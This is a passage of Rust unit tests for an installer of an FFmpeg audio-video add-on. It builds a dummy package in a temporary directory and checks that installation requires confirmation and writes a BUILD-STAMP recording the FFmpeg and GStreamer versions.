    assert!(matches!(stamp_state_with(&addon, &map_line("0.1.0-alpha.*"), "0.1.0-alpha.1", "1.24.6"), StampState::Stale(_)));
}

#[test]
fn installing_the_package_built_here_through_the_installer_writes_the_stamp() {
    use crate::avaddon_install::{plan, run, Places};
    let d = temp("inst");
    let e = entry();
    let names: Vec<String> = e.sonames.clone();
    // a package in the layout package-av-addon.sh makes
    let root = d.join("pkgsrc/ffmpeg-libs-6.1.5");
    std::fs::create_dir_all(root.join("lib")).unwrap();
    for n in &names {
        std::fs::write(root.join("lib").join(n), vec![7u8; 2048]).unwrap();
    }
    std::fs::write(root.join("COPYING.LGPLv2.1"), "lgpl").unwrap();
    std::fs::write(root.join("SOURCE-OFFER.txt"), "offer").unwrap();
    std::fs::write(root.join("NOTICE"), "FFmpeg version: 6.1.5\n  ./configure --prefix=/usr --disable-gpl --disable-nonfree\n").unwrap();
    let pkg = crate::avaddon_install::local_dir(&d);
    std::fs::create_dir_all(&pkg).unwrap();
    let name = format!("ffmpeg-libs-6.1.5-linux-musl-{}.tar.gz", std::env::consts::ARCH);
    let st = std::process::Command::new("tar").arg("czf").arg(pkg.join(&name)).arg("-C").arg(d.join("pkgsrc")).arg("ffmpeg-libs-6.1.5").status().unwrap();
    assert!(st.success());
    save_built_here_with(&d, &name, &e, "1.24.6").unwrap();
    let places = Places { data: d.clone(), media_root: d.join("none"), dev_drop: None, boot_packages: None, machine: std::env::consts::ARCH.into(), system_dirs: vec![], sonames: names };
    assert!(plan(&places).source.is_some(), "the built package goes through the existing review: {:?}", plan(&places).review);
    assert!(run(&places, false, &|_, _| Err("no network".into())).is_err(), "never installed without the confirmation");
    run(&places, true, &|_, _| Err("no network".into())).unwrap();
    let stamp = std::fs::read_to_string(crate::avaddon::addon_dir(&d).join("BUILD-STAMP")).unwrap();
    assert!(stamp.contains("entry 0.1.0-alpha.* 6.1.5") && stamp.contains("gstreamer 1.24.6"), "{stamp}");
}
